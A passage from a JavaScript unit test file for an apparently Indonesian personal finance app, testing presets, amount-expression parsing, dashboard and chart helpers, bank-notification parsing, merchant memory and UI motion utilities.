    assert.deepEqual(withTime.row.tags, ['motor', 'harian', 'time:07:15']);

    const withoutTime = buildTransactionRowFromPreset({
      preset: {
        id: 'p2',
        label: 'Parkir',
        type: 'expense',
        amount: 2000,
        wallet_id: 'w-tunai',
        category_id: '12',
        includeCurrentTime: false,
      },
      userId: 'u-1',
      wallets,
      categories,
      now,
    });
    assert.equal(withoutTime.error, null);
    assert.deepEqual(withoutTime.row.tags, []);

    const missingWallet = buildTransactionRowFromPreset({
      preset: { label: 'Bad', type: 'expense', amount: 1000, wallet_id: 'missing', category_id: '12' },
      userId: 'u-1',
      wallets,
      categories,
      now,
    });
    assert.ok(missingWallet.error);

    const store = new Map();
    globalThis.window = {
      localStorage: {
        getItem: (k) => (store.has(k) ? store.get(k) : null),
        setItem: (k, v) => store.set(k, v),
        removeItem: (k) => store.delete(k),
      },
      dispatchEvent: () => {},
    };

    const user = { id: 'u-99', user_metadata: {} };
    await saveQuickPresets(null, user, [
      { label: 'Makan Siang', type: 'expense', amount: 20000, wallet_id: 'w-tunai', category_id: '12' },
    ], { syncMetadata: false });
    assert.equal(loadQuickPresets(user).length, 1);

    clearLocalPresetsCache('u-99');
    clearLocalHabitCaches('u-99');
    assert.equal(store.has('lar-finance-quick-presets:u-99'), false);
    assert.equal(store.has('lar-finance-daily-reminder:u-99'), false);
  });
});

describe('UI Enhancements V4.0 (uiEnhancementsV40)', () => {
  it('safely evaluates arithmetic expressions, thousand separators, k/rb shorthand, and rejects invalid/unsafe formulas', () => {
    assert.deepEqual(evaluateAmountExpression(''), { valid: false, value: 0, isExpression: false, error: '' });
    assert.deepEqual(evaluateAmountExpression('15000'), { valid: true, value: 15000, isExpression: false, error: '' });
    assert.deepEqual(evaluateAmountExpression('15.000'), { valid: true, value: 15000, isExpression: false, error: '' });
    assert.deepEqual(evaluateAmountExpression('15.000 + 7.500'), { valid: true, value: 22500, isExpression: true, error: '' });
    assert.deepEqual(evaluateAmountExpression('25k * 2'), { valid: true, value: 50000, isExpression: true, error: '' });
    assert.deepEqual(evaluateAmountExpression('1,5k + 500'), { valid: true, value: 2000, isExpression: true, error: '' });
    assert.deepEqual(evaluateAmountExpression('12rb'), { valid: true, value: 12000, isExpression: true, error: '' });
    assert.deepEqual(evaluateAmountExpression('10000 + 5000 * 2'), { valid: true, value: 20000, isExpression: true, error: '' });
    assert.deepEqual(evaluateAmountExpression('(10k + 5k) × 2'), { valid: true, value: 30000, isExpression: true, error: '' });
    assert.deepEqual(evaluateAmountExpression('100000 ÷ 4'), { valid: true, value: 25000, isExpression: true, error: '' });

    assert.equal(evaluateAmountExpression('10000 / 0').valid, false);
    assert.equal(evaluateAmountExpression('5000 - 12000').valid, false);
    assert.equal(evaluateAmountExpression('alert(1)').valid, false);
    assert.equal(evaluateAmountExpression('10000 +').valid, false);
    assert.equal(evaluateAmountExpression('(10k + 5k').valid, false);
  });

  it('sanitizes appearance settings and resolves system/light/dark modes correctly', () => {
    const clean = sanitizeAppearanceSettings({
      mode: 'invalid',
      accent: 'neon-purple',
      density: 'huge',
      reducedBlur: 1,
    });
    assert.deepEqual(clean, {
      mode: 'system',
      accent: 'slate',
      density: 'comfortable',
      reducedBlur: true,
    });

    const amoled = sanitizeAppearanceSettings({ mode: 'dark', accent: 'amoled', density: 'compact', reducedBlur: false });
    assert.deepEqual(amoled, { mode: 'dark', accent: 'amoled', density: 'compact', reducedBlur: false });

    assert.equal(resolveEffectiveDark('dark', false), true);
    assert.equal(resolveEffectiveDark('light', true), false);
    assert.equal(resolveEffectiveDark('system', true), true);
    assert.equal(resolveEffectiveDark('system', false), false);
  });

  it('preserves user dashboard layout order, restores missing widgets, and handles boundary moves', () => {
    const partial = sanitizeDashboardLayout([
      { id: 'recentTransactions', visible: false },
      { id: 'unknownWidget', visible: true },
      { id: 'quickPresets', visible: true },
    ]);
    assert.equal(partial.length, DEFAULT_DASHBOARD_WIDGETS.length);
    assert.equal(partial[0].id, 'recentTransactions');
    assert.equal(partial[0].visible, false);
    assert.equal(partial[1].id, 'quickPresets');
    assert.ok(partial.some((w) => w.id === 'miniAnalytics' && w.visible === true));

    const movedUpBoundary = moveDashboardWidget(partial, 'recentTransactions', 'up');
    assert.equal(movedUpBoundary[0].id, 'recentTransactions');

    const movedDown = moveDashboardWidget(partial, 'recentTransactions', 'down');
    assert.equal(movedDown[0].id, 'quickPresets');
    assert.equal(movedDown[1].id, 'recentTransactions');
  });

  it('aggregates 7-day spending series and top expense categories with Others rollup', () => {
    const refDate = new Date('2026-12-25T10:00:00');
    const txList = [
      { category_id: 1, amount: 50000, transaction_date: '2026-12-25', categories: { name: 'Makan', type: 'expense', icon: 'utensils' } },
      { category_id: 1, amount: 25000, transaction_date: '2026-12-23', categories: { name: 'Makan', type: 'expense', icon: 'utensils' } },
      { category_id: 2, amount: 40000, transaction_date: '2026-12-20', categories: { name: 'Bensin', type: 'expense', icon: 'fuel' } },
      { category_id: 3, amount: 20000, transaction_date: '2026-12-19', categories: { name: 'Kopi', type: 'expense', icon: 'coffee' } },
      { category_id: 4, amount: 15000, transaction_date: '2026-12-10', categories: { name: 'Parkir', type: 'expense', icon: 'car' } },
      { category_id: 5, amount: 5000, transaction_date: '2026-12-10', categories: { name: 'Donasi', type: 'expense', icon: 'heart' } },
      { category_id: 9, amount: 500000, transaction_date: '2026-12-25', categories: { name: 'Gaji', type: 'income', icon: 'wallet' } },
    ];

    const series = buildSevenDaySpendingSeries(txList, refDate);
    assert.equal(series.length, 7);
    assert.equal(series[0].date, '2026-12-19');
    assert.equal(series[0].expense, 20000);
    assert.equal(series[6].date, '2026-12-25');
    assert.equal(series[6].expense, 50000);
    assert.equal(series[6].income, 500000);

    const topCats = buildTopExpenseCategories(txList, 3);
    assert.equal(topCats.total, 155000);
    assert.equal(topCats.items.length, 4);
    assert.equal(topCats.items[0].name, 'Makan');
    assert.equal(topCats.items[0].amount, 75000);
    assert.equal(topCats.items[3].id, '__others__');
    assert.equal(topCats.items[3].amount, 20000);
  });

  it('auto-detects wallet brand finishes, respects custom overrides, and calculates positive/deficit allocations', () => {
    assert.equal(resolveWalletVisual('BCA Utama').id, 'ocean');
    assert.equal(resolveWalletVisual('BCA Utama').badge, 'BANK');
    assert.equal(resolveWalletVisual('GoPay').badge, 'E-WALLET');
    assert.equal(resolveWalletVisual('Tunai Dompet').badge, 'TUNAI');
    assert.equal(resolveWalletVisual('BCA Utama', 'forest').id, 'forest');
    assert.equal(resolveWalletVisual('BCA Utama', 'forest').isCustom, true);

    const allocation = computeWalletAllocations([
      { id: '1', name: 'BCA', current_balance: 750000 },
      { id: '2', name: 'GoPay', current_balance: 250000 },
      { id: '3', name: 'Kartu Kredit', current_balance: -100000 },
    ], {});

    assert.equal(allocation.positiveTotal, 1000000);
    assert.equal(allocation.deficitTotal, -100000);
    assert.equal(allocation.segments.length, 2);
    assert.equal(allocation.segments[0].name, 'BCA');
    assert.equal(allocation.segments[0].percent, 75);
    assert.equal(allocation.segments[1].percent, 25);
  });

  it('ranks Command Palette items accurately with Indonesian keyword matching', () => {
    const budgetHits = filterCommandItems(COMMAND_ROUTES, 'budget');
    assert.equal(budgetHits[0].path, '/budget');

    const amoledHits = filterCommandItems(COMMAND_ROUTES, 'amoled');
    assert.equal(amoledHits[0].path, '/profile');

    const hutangHits = filterCommandItems(COMMAND_ROUTES, 'hutang');
    assert.equal(hutangHits[0].path, '/debts');

    const emptyHits = filterCommandItems(COMMAND_ROUTES, '');
    assert.equal(emptyHits.length, COMMAND_ROUTES.length);
  });
});

describe('Mobile Tab-Swipe & Pull-to-Refresh Helpers', () => {
  it('matches the mobile navbar tab order and resolves adjacent tabs with boundary checks', () => {
    assert.deepEqual(
      MOBILE_TAB_ROUTES.map((tab) => tab.path),
      ['/', '/rekap', '/input', '/wallet', '/planning']
    );

    assert.equal(getAdjacentMobileTab('/', 'prev'), null);
    assert.equal(getAdjacentMobileTab('/', 'next')?.path, '/rekap');
    assert.equal(getAdjacentMobileTab('/input', 'prev')?.path, '/rekap');
    assert.equal(getAdjacentMobileTab('/input', 'next')?.path, '/wallet');
    assert.equal(getAdjacentMobileTab('/planning', 'prev')?.path, '/wallet');
    assert.equal(getAdjacentMobileTab('/planning', 'next'), null);
    assert.equal(getAdjacentMobileTab('/budget', 'next'), null);
    assert.equal(getAdjacentMobileTab('/profile', 'prev'), null);
  });

  it('applies smooth monotonic rubber-band damping for pull-to-refresh and tab-swipe drag', () => {
    assert.equal(computeDampedPull(0), 0);
    assert.equal(computeDampedPull(-30), 0);
    const p1 = computeDampedPull(50);
    const p2 = computeDampedPull(140);
    const p3 = computeDampedPull(800);
    assert.ok(p1 > 0 && p2 > p1 && p3 > p2 && p3 < 104);

    assert.equal(computeDampedSwipe(0), 0);
    assert.ok(computeDampedSwipe(-80, { hasTarget: true }) < -50);
    assert.ok(Math.abs(computeDampedSwipe(-200, { hasTarget: false })) <= 26);
    assert.equal(computeDampedSwipe(100, { hasTarget: true }), 72);
  });

  it('commits horizontal swipes by distance or fast flick while ignoring short slow drags', () => {
    assert.equal(shouldCommitSwipe({ dx: -72, durationMs: 320 }), 'next');
    assert.equal(shouldCommitSwipe({ dx: 70, durationMs: 350 }), 'prev');
    assert.equal(shouldCommitSwipe({ dx: -40, durationMs: 80 }), 'next');
    assert.equal(shouldCommitSwipe({ dx: 38, durationMs: 75 }), 'prev');
    assert.equal(shouldCommitSwipe({ dx: -40, durationMs: 280 }), null);
    assert.equal(shouldCommitSwipe({ dx: 20, durationMs: 60 }), null);
  });

  it('preserves proportional vertical scroll position across tab swipes with top/bottom snapping', () => {
    // Top snap
    assert.equal(computeScrollRatio({ scrollY: 0, scrollHeight: 2200, innerHeight: 800 }), 0);
    assert.equal(computeScrollRatio({ scrollY: 20, scrollHeight: 2200, innerHeight: 800 }), 0);
    assert.equal(computeTargetScrollTop({ ratio: 0, targetScrollHeight: 3600, innerHeight: 800 }), 0);

    // Bottom snap (>= 94% maps to 1) across taller and shorter destination pages
    const bottomRatio = computeScrollRatio({ scrollY: 1350, scrollHeight: 2200, innerHeight: 800 });
    assert.equal(bottomRatio, 1);
    assert.equal(computeTargetScrollTop({ ratio: bottomRatio, targetScrollHeight: 3600, innerHeight: 800 }), 2800);
    assert.equal(computeTargetScrollTop({ ratio: bottomRatio, targetScrollHeight: 1200, innerHeight: 800 }), 400);

    // Mid-page proportional mapping
    assert.equal(computeScrollRatio({ scrollY: 700, scrollHeight: 2200, innerHeight: 800 }), 0.5);
    assert.equal(computeTargetScrollTop({ ratio: 0.5, targetScrollHeight: 3600, innerHeight: 800 }), 1400);

    // Non-scrollable and invalid values return 0 safely
    assert.equal(computeScrollRatio({ scrollY: 0, scrollHeight: 810, innerHeight: 800 }), 0);
    assert.equal(computeTargetScrollTop({ ratio: 1, targetScrollHeight: 750, innerHeight: 800 }), 0);
    assert.equal(computeScrollRatio({ scrollY: Number.NaN, scrollHeight: 2200, innerHeight: 800 }), 0);
    assert.equal(computeTargetScrollTop({ ratio: Number.NaN, targetScrollHeight: 3600, innerHeight: 800 }), 0);
  });
});

describe('Calendar Heatmap & Planning Live Badges (V4.0 Polish)', () => {
  it('computes spending heat intensity tiers and no-spend streaks only across elapsed days', () => {
    assert.equal(getSpendingHeatLevel(0, 100000), 0);
    assert.equal(getSpendingHeatLevel(20000, 100000), 1);
    assert.equal(getSpendingHeatLevel(50000, 100000), 2);
    assert.equal(getSpendingHeatLevel(75000, 100000), 3);
    assert.equal(getSpendingHeatLevel(100000, 100000), 4);

    const currentDate = new Date(2026, 11, 1);
    const days = [
      new Date(2026, 10, 30), // outside December
      new Date(2026, 11, 1),
      new Date(2026, 11, 2),
      new Date(2026, 11, 3),
      new Date(2026, 11, 4),
      new Date(2026, 11, 5),
      new Date(2026, 11, 6), // future relative to todayStr
    ];
    const byDay = {
      '2026-12-01': { expense: 0 },
      '2026-12-02': { expense: 0 },
      '2026-12-03': { expense: 100000 },
      '2026-12-04': { expense: 20000 },
      '2026-12-05': { expense: 0 },
    };

    const stats = computeCalendarHeatmapStats(days, byDay, currentDate, '2026-12-05');
    assert.equal(stats.maxExpense, 100000);
    assert.equal(stats.elapsedDays, 5);
    assert.equal(stats.noSpendDays, 3);
    assert.equal(stats.spendDays, 2);
    assert.equal(stats.longestNoSpendStreak, 2);
    assert.equal(stats.currentNoSpendStreak, 1);
    assert.equal(stats.avgSpendPerActiveDay, 60000);
    assert.equal(stats.levelsByDate['2026-12-03'], 4);
    assert.equal(stats.levelsByDate['2026-12-04'], 1);
    assert.equal(stats.levelsByDate['2026-12-05'], 0);
    assert.equal(stats.levelsByDate['2026-11-30'], undefined);
  });

  it('builds accurate Planning Hub status badges for budgets, bills, inbox, savings, debts, trash, and sheets', () => {
    const overBadges = buildPlanningLiveBadges({
      budgets: [{ category_id: 1, amount: 100000 }, { category_id: 2, amount: 100000 }],
      monthTx: [
        { category_id: 1, amount: 120000, categories: { type: 'expense' } },
        { category_id: 2, amount: 80000, categories: { type: 'expense' } },
      ],
      subscriptions: [{ id: 1 }, { id: 2 }],
      unpaidSubscriptionsCount: 1,
      inboxCount: 3,
      goals: [{ current_amount: 640000, target_amount: 1000000 }],
      debts: [
        { id: 'd1', kind: 'payable', original_amount: 500000 },
        { id: 'd2', kind: 'receivable', original_amount: 200000 },
      ],
      debtPayments: [
        { debt_id: 'd1', amount: 100000 },
        { debt_id: 'd2', amount: 200000 },
      ],
      trashCount: 2,
      sheetsConnected: true,
    });

    assert.deepEqual(overBadges['/budget'], { text: '1 lewat batas', tone: 'rose' });
    assert.deepEqual(overBadges['/subscription'], { text: '1 belum bayar', tone: 'amber' });
    assert.deepEqual(overBadges['/inbox'], { text: '3 draft', tone: 'amber' });
    assert.deepEqual(overBadges['/savings'], { text: '64% tercapai', tone: 'neutral' });
    assert.deepEqual(overBadges['/debts'], { text: '1 aktif', tone: 'rose' });
    assert.deepEqual(overBadges['/trash'], { text: '2 item', tone: 'neutral' });
    assert.deepEqual(overBadges['/sheets'], { text: 'Tersambung', tone: 'emerald' });

    const safeBadges = buildPlanningLiveBadges({
      budgets: [{ category_id: 1, amount: 500000 }],
      monthTx: [{ category_id: 1, amount: 100000, categories: { type: 'expense' } }],
      subscriptions: [{ id: 1 }],
      unpaidSubscriptionsCount: 0,
    });
    assert.deepEqual(safeBadges['/budget'], { text: '1 aman', tone: 'emerald' });
    assert.deepEqual(safeBadges['/subscription'], { text: 'Lunas semua', tone: 'emerald' });
  });
});

describe('Bank Notification Auto-Capture Parser V4.1', () => {
  it('parses myBCA QRIS payment and ignores ending balance clause', () => {
    const res = parseBankNotification({
      app: 'myBCA',
      title: 'myBCA',
      body: 'Pembayaran QRIS Rp28.000 ke Kopi Kenangan berhasil. Saldo akhir Rp 5.822.000.',
      now: new Date('2026-12-27T10:00:00Z'),
    });

    assert.equal(res.ignored, false);
    assert.equal(res.type, 'expense');
    assert.equal(res.amount, 28000);
    assert.equal(res.description, 'Kopi Kenangan');
    assert.equal(res.bankLabel, 'BCA');
    assert.equal(res.methodTag, 'qris');
    assert.equal(res.transactionDate, '2026-12-27');
    assert.ok(res.tags.includes('qris'));
    assert.ok(res.tags.includes('auto'));
  });

  it('parses Livin Mandiri VA payment without mistaking balance or fee for amount', () => {
    const amount = extractIndonesianAmount(
      'Biaya admin Rp 2.500. Pembayaran Virtual Account Tokopedia sebesar Rp 145.000 berhasil. Sisa saldo Rp 2.455.000.'
    );
    assert.equal(amount, 145000);

    const parsed = parseBankNotification({
      app: "Livin' by Mandiri",
      title: 'Transaksi Berhasil',
      body: 'Pembayaran Virtual Account Tokopedia sebesar Rp 145.000 berhasil. Sisa saldo Rp 2.455.000.',
    });
    assert.equal(parsed.ignored, false);
    assert.equal(parsed.type, 'expense');
    assert.equal(parsed.amount, 145000);
    assert.equal(parsed.description, 'VA Tokopedia');
    assert.equal(parsed.bankLabel, 'Mandiri');
    assert.equal(parsed.methodTag, 'va');
  });

  it('parses incoming transfer with international IDR comma format as income', () => {
    const parsed = parseBankNotification({
      app: 'SeaBank',
      title: 'Dana Masuk',
      body: 'Transfer masuk IDR 1,500,000.00 dari BUDI SANTOSO berhasil diterima. Saldo sekarang Rp 4.100.000.',
    });
    assert.equal(parsed.ignored, false);
    assert.equal(parsed.type, 'income');
    assert.equal(parsed.amount, 1500000);
    assert.equal(parsed.description, 'Transfer dari Budi Santoso');
    assert.equal(parsed.bankLabel, 'SeaBank');
  });

  it('filters OTP codes and marketing promos while keeping completed transactions', () => {
    const otp = parseBankNotification({
      app: 'myBCA',
      title: 'Kode OTP',
      body: 'Jangan bagikan kode verifikasi 123456. Rp 0.',
    });
    assert.equal(otp.ignored, true);

    const promo = parseBankNotification({
      app: 'GoPay',
      title: 'Promo Spesial!',
      body: 'Cashback hingga Rp 50.000 pakai voucher GoPay hari ini. Klaim sekarang!',
    });
    assert.equal(promo.ignored, true);
  });

  it('matches wallets accurately and distinguishes blu by BCA Digital vs myBCA', () => {
    const wallets = [
      { id: 'w-bca', name: 'BCA Utama' },
      { id: 'w-blu', name: 'blu by BCA Digital' },
      { id: 'w-gopay', name: 'GoPay' },
      { id: 'w-mandiri', name: 'Mandiri Tabungan' },
    ];

    assert.equal(matchWalletForBankApp(wallets, 'blu by BCA', 'QRIS Rp15.000'), 'w-blu');
    assert.equal(matchWalletForBankApp(wallets, 'myBCA', 'QRIS Rp28.000'), 'w-bca');
    assert.equal(matchWalletForBankApp(wallets, 'GoPay', 'Pembayaran Indomaret Rp54.500'), 'w-gopay');
    assert.equal(matchWalletForBankApp(wallets, "Livin' by Mandiri", 'VA Rp100.000'), 'w-mandiri');
  });

  it('parses English myBCA Financial Diary expense and income notifications accurately', () => {
    const transferSpend = parseBankNotification({
      app: 'myBCA',
      title: 'Financial Diary',
      body: 'You spent IDR 50,000.00 at Account Transfer.',
    });
    assert.equal(transferSpend.ignored, false);
    assert.equal(transferSpend.type, 'expense');
    assert.equal(transferSpend.amount, 50000);
    assert.equal(transferSpend.description, 'Account Transfer');
    assert.equal(transferSpend.bankLabel, 'BCA');
    assert.equal(transferSpend.methodTag, 'transfer');

    const foodSpend = parseBankNotification({
      app: 'myBCA',
      title: 'Financial Diary',
      body: 'You spent IDR 10,000.00 at Food & Beverage.',
    });
    assert.equal(foodSpend.ignored, false);
    assert.equal(foodSpend.type, 'expense');
    assert.equal(foodSpend.amount, 10000);
    assert.equal(foodSpend.description, 'Food & Beverage');
    assert.equal(foodSpend.bankLabel, 'BCA');

    const blankApp = parseBankNotification({
      app: '',
      title: 'Financial Diary',
      body: 'You spent IDR 10,000.00 at Food & Beverage.',
    });
    assert.equal(blankApp.bankLabel, 'BCA');
    assert.equal(matchWalletForBankApp([{ id: 'w-bca', name: 'BCA' }], '', 'Financial Diary You spent IDR 10,000.00'), 'w-bca');

    const incomeFrom = parseBankNotification({
      app: 'myBCA',
      title: 'Financial Diary',
      body: 'You received IDR 250,000.00 from SITI RAHMA.',
    });
    assert.equal(incomeFrom.ignored, false);
    assert.equal(incomeFrom.type, 'income');
    assert.equal(incomeFrom.amount, 250000);
    assert.equal(incomeFrom.description, 'Transfer dari Siti Rahma');

    const incomeAt = parseBankNotification({
      app: 'myBCA',
      title: 'Financial Diary',
      body: 'You received IDR 5,000,000.00 at Salary.',
    });
    assert.equal(incomeAt.ignored, false);
    assert.equal(incomeAt.type, 'income');
    assert.equal(incomeAt.amount, 5000000);
    assert.equal(incomeAt.description, 'Salary');
  });

  it('detects unbound iOS Shortcuts literal placeholder fields without flagging real notifications', () => {
    assert.equal(isUnboundShortcutPlaceholder({ app: 'App', title: 'Title', body: 'Body' }), true);
    assert.equal(isUnboundShortcutPlaceholder({ app: 'myBCA', title: 'Title', body: 'Body' }), true);
    assert.equal(
      isUnboundShortcutPlaceholder({
        app: 'myBCA',
        title: 'Financial Diary',
        body: 'You spent IDR 10,000.00 at Food & Beverage.',
      }),
      false
    );
  });
});

describe('Visual Analytics V4.1 (Donut & Cashflow Sankey)', () => {
  it('builds Donut slices summing to 100% with tail rollup and valid SVG paths', () => {
    const tx = [
      { amount: 500000, categories: { name: 'Makan', type: 'expense' } },
      { amount: 250000, categories: { name: 'Transport', type: 'expense' } },
      { amount: 150000, categories: { name: 'Kopi', type: 'expense' } },
      { amount: 60000, categories: { name: 'Belanja', type: 'expense' } },
      { amount: 40000, categories: { name: 'Parkir', type: 'expense' } },
      { amount: 2000000, categories: { name: 'Gaji', type: 'income' } },
    ];

    const donut = buildCategoryDonutData(tx, { mode: 'expense', maxSlices: 4 });
    assert.equal(donut.total, 1000000);
    assert.equal(donut.count, 5);
    assert.equal(donut.slices.length, 4);
    assert.equal(donut.slices[0].name, 'Makan');
    assert.equal(donut.slices[3].isOther, true);
    assert.equal(donut.slices[3].amount, 100000);

    const pctSum = donut.slices.reduce((sum, s) => sum + s.percent, 0);
    assert.ok(Math.abs(pctSum - 100) < 0.001);
    donut.slices.forEach((slice) => {
      assert.ok(slice.pathD.startsWith('M ') && slice.pathD.endsWith('Z'));
    });

    const single = buildCategoryDonutData(
      [{ amount: 2000000, categories: { name: 'Gaji', type: 'income' } }],
      { mode: 'income' }
    );
    assert.equal(single.slices.length, 1);
    assert.ok(single.slices[0].pathD.includes('A 86 86'));
  });

  it('conserves cashflow across Sankey columns for both surplus and deficit periods', () => {
    // Surplus case: income > expense → creates Sisa / Surplus node
    const surplusTx = [
      { amount: 5000000, wallet_id: 'w-bca', wallets: { name: 'BCA' }, categories: { name: 'Gaji', type: 'income' } },
      { amount: 1500000, wallet_id: 'w-bca', wallets: { name: 'BCA' }, categories: { name: 'Makan', type: 'expense' } },
      { amount: 500000, wallet_id: 'w-bca', wallets: { name: 'BCA' }, categories: { name: 'Transport', type: 'expense' } },
    ];
    const surplus = buildCashflowSankeyData(surplusTx);
    assert.equal(surplus.isEmpty, false);
    assert.equal(surplus.totalIncome, 5000000);
    assert.equal(surplus.totalExpense, 2000000);
    assert.equal(surplus.net, 3000000);
    assert.ok(surplus.nodes.some((n) => n.key === '__surplus__' && n.value === 3000000));

    const inSum = surplus.links.filter((l) => l.targetId === 'w:w-bca').reduce((s, l) => s + l.value, 0);
    const outSum = surplus.links.filter((l) => l.sourceId === 'w:w-bca').reduce((s, l) => s + l.value, 0);
    assert.equal(inSum, outSum);
    assert.equal(inSum, 5000000);

    // Deficit case: expense > income → creates Saldo Dompet synthetic source
    const deficitTx = [
      { amount: 200000, wallet_id: 'w-gp', wallets: { name: 'GoPay' }, categories: { name: 'Bonus', type: 'income' } },
      { amount: 700000, wallet_id: 'w-gp', wallets: { name: 'GoPay' }, categories: { name: 'Belanja', type: 'expense' } },
    ];
    const deficit = buildCashflowSankeyData(deficitTx);
    assert.ok(deficit.nodes.some((n) => n.key === '__wallet_balance__' && n.value === 500000));
    const defIn = deficit.links.filter((l) => l.targetId === 'w:w-gp').reduce((s, l) => s + l.value, 0);
    const defOut = deficit.links.filter((l) => l.sourceId === 'w:w-gp').reduce((s, l) => s + l.value, 0);
    assert.equal(defIn, defOut);
    assert.equal(defIn, 700000);
    deficit.links.forEach((link) => {
      assert.ok(link.pathD.startsWith('M ') && link.pathD.endsWith('Z'));
    });

    // Empty state
    assert.equal(buildCashflowSankeyData([]).isEmpty, true);
  });
});

describe('Merchant Memory & Trusted Auto-Approve V4.2 (merchantMemoryV42)', () => {
  it('normalizes merchant keys consistently across punctuation, spacing, and casing', () => {
    assert.equal(normalizeMerchantKey('  Kopi Kenangan - Senayan! '), 'kopi kenangan senayan');
    assert.equal(normalizeMerchantKey('QRIS_BCA/Indomaret.001'), 'qris bca indomaret 001');
    assert.equal(normalizeMerchantKey(''), '');
    assert.equal(normalizeMerchantKey(null), '');
  });

  it('approves automatically only when merchant is trusted and category + wallet resolve', () => {
    assert.equal(
      shouldAutoApproveMerchant({ auto_approve: true }, { resolvedCategoryId: 5, resolvedWalletId: 'w1' }),
      true
    );
    assert.equal(
      shouldAutoApproveMerchant({ auto_approve: false }, { resolvedCategoryId: 5, resolvedWalletId: 'w1' }),
      false
    );
    assert.equal(
      shouldAutoApproveMerchant({ auto_approve: true }, { resolvedCategoryId: null, resolvedWalletId: 'w1' }),
      false
    );
    assert.equal(
      shouldAutoApproveMerchant({ auto_approve: true }, { resolvedCategoryId: 5, resolvedWalletId: null }),
      false
    );
    assert.equal(shouldAutoApproveMerchant(null, { resolvedCategoryId: 5, resolvedWalletId: 'w1' }), false);
  });

  it('prioritizes trusted or repeated memory over manual rules and guards category type', () => {
    const categories = [
      { id: 10, name: 'Kopi', type: 'expense' },
      { id: 11, name: 'Makan', type: 'expense' },
      { id: 20, name: 'Gaji', type: 'income' },
    ];

    // Trusted memory overrides rule
    assert.equal(
      resolveLearnedSuggestion({ category_id: 10, hit_count: 1, auto_approve: true }, { category_id: 11 }, categories, 'expense'),
      10
    );
    // Repeated memory (hit_count >= 2) overrides rule
    assert.equal(
      resolveLearnedSuggestion({ category_id: 10, hit_count: 2, auto_approve: false }, { category_id: 11 }, categories, 'expense'),
      10
    );
    // Single untrusted memory defers to explicit rule
    assert.equal(
      resolveLearnedSuggestion({ category_id: 10, hit_count: 1, auto_approve: false }, { category_id: 11 }, categories, 'expense'),
      11
    );
    // Single untrusted memory is used when no rule matches
    assert.equal(
      resolveLearnedSuggestion({ category_id: 10, hit_count: 1, auto_approve: false }, null, categories, 'expense'),
      10
    );
    // Type mismatch is rejected
    assert.equal(
      resolveLearnedSuggestion({ category_id: 20, hit_count: 5, auto_approve: true }, null, categories, 'expense'),
      null
    );
  });
});

describe('iOS Fluid Motion Helpers V4.2 (iosMotionV42)', () => {
  it('splits formatted currency strings into stable right-aligned rolling digit tokens', () => {
    const tokens = splitRollingNumberTokens('Rp12.500');
    assert.equal(tokens.length, 8);
    assert.equal(tokens[0].isDigit, false);
    assert.equal(tokens[0].char, 'R');
    assert.equal(tokens[2].isDigit, true);
    assert.equal(tokens[2].digit, 1);
    assert.equal(tokens[2].placeFromRight, 4);
    assert.equal(tokens[2].key, 'd-4');
    assert.equal(tokens[4].isDigit, false);
    assert.equal(tokens[4].char, '.');
    assert.equal(tokens[7].digit, 0);
    assert.equal(tokens[7].placeFromRight, 0);
    assert.equal(tokens[7].key, 'd-0');
    assert.deepEqual(splitRollingNumberTokens(''), []);
  });

  it('computes Apple Wallet 3D stacked card layout with circular active index and peek limit', () => {
    assert.deepEqual(computeWalletStackLayout(0, 0), []);

    const layout = computeWalletStackLayout(5, 1, 4);
    assert.equal(layout.length, 5);
    const active = layout.find((item) => item.index === 1);
    assert.equal(active.isActive, true);
    assert.equal(active.stackPos, 0);
    assert.equal(active.scale, 1);
    assert.equal(active.opacity, 1);
    assert.equal(active.zIndex, 5);

    const next = layout.find((item) => item.index === 2);
    assert.equal(next.stackPos, 1);
    assert.ok(next.scale < active.scale);
    assert.ok(next.y < active.y);

    // Negative index wraps safely around total
    const wrapped = computeWalletStackLayout(3, -1);
    assert.equal(wrapped.find((item) => item.isActive).index, 2);

    // Cards past maxPeek are hidden
    const six = computeWalletStackLayout(6, 0, 3);
    assert.equal(six.find((item) => item.index === 4).visible, false);
    assert.equal(six.find((item) => item.index === 4).opacity, 0);
  });

  it('validates Haptic Touch timing, movement tolerance, and safe haptic invocation', () => {
    assert.ok(HAPTIC_PRESS_TIMING.holdDelayMs > 0);
    assert.ok(HAPTIC_PRESS_TIMING.holdDelayMs < HAPTIC_PRESS_TIMING.triggerMs);
    assert.ok(HAPTIC_PRESS_TIMING.popBeatMs > 0);
    assert.ok(HAPTIC_PRESS_TIMING.popResetMs > HAPTIC_PRESS_TIMING.popBeatMs);

    assert.equal(shouldCancelLongPress({ dx: 0, dy: 0 }), false);
    assert.equal(shouldCancelLongPress({ dx: 8, dy: -8 }), false);
    assert.equal(shouldCancelLongPress({ dx: 9, dy: 0 }), true);
    assert.equal(shouldCancelLongPress({ dx: 0, dy: -9 }), true);
    assert.equal(shouldCancelLongPress({ dx: Number.NaN, dy: Number.NaN }), false);

    assert.doesNotThrow(() => triggerLightHaptic(14));
  });
});

describe('resolveTransactionWalletId', () => {
  const wallets = [
    { id: 'w-bca', name: 'BCA' },
    { id: 'w-cash', name: 'Cash' },
    { id: 'w-gopay', name: 'GoPay' },
  ];

  it('preserves exact wallet_id even when another wallet is first in the list', () => {
    assert.equal(
      resolveTransactionWalletId({ wallet_id: 'w-cash', payment_method: 'BCA' }, wallets),
      'w-cash'
    );
    assert.equal(
      resolveTransactionWalletId({ wallet_id: 2 }, [{ id: 1, name: 'BCA' }, { id: 2, name: 'Cash' }]),
      '2'
    );
  });

  it('keeps transaction.wallet_id when wallets list has not finished loading', () => {
    assert.equal(
      resolveTransactionWalletId({ wallet_id: 'w-cash', payment_method: 'Cash' }, []),
      'w-cash'
    );
  });

  it('resolves legacy rows with null wallet_id using case-insensitive payment_method or wallets.name', () => {
    assert.equal(
      resolveTransactionWalletId({ wallet_id: null, payment_method: 'Cash' }, wallets),
      'w-cash'
    );
    assert.equal(
      resolveTransactionWalletId({ wallet_id: null, payment_method: ' cash ' }, wallets),
      'w-cash'
    );
  });

  it('resolves deleted or unknown wallet_id by wallets.name and falls back to first wallet only when unmatched', () => {
    assert.equal(
      resolveTransactionWalletId({ wallet_id: 'old-cash-id', wallets: { name: 'Cash' } }, wallets),
      'w-cash'
    );
    assert.equal(
      resolveTransactionWalletId({ wallet_id: 'deleted-id', payment_method: 'Unknown' }, wallets),
      'w-bca'
    );
    assert.equal(resolveTransactionWalletId(null, wallets), 'w-bca');
  });
});

describe('Time-Machine Wealth Scrubber V4.3 (wealthScrubberV43)', () => {
  it('anchors today to live reconciled wallet balance, walks backward, and captures largest daily tx', () => {
    const now = new Date(2026, 11, 28, 12, 0, 0); // 2026-12-28
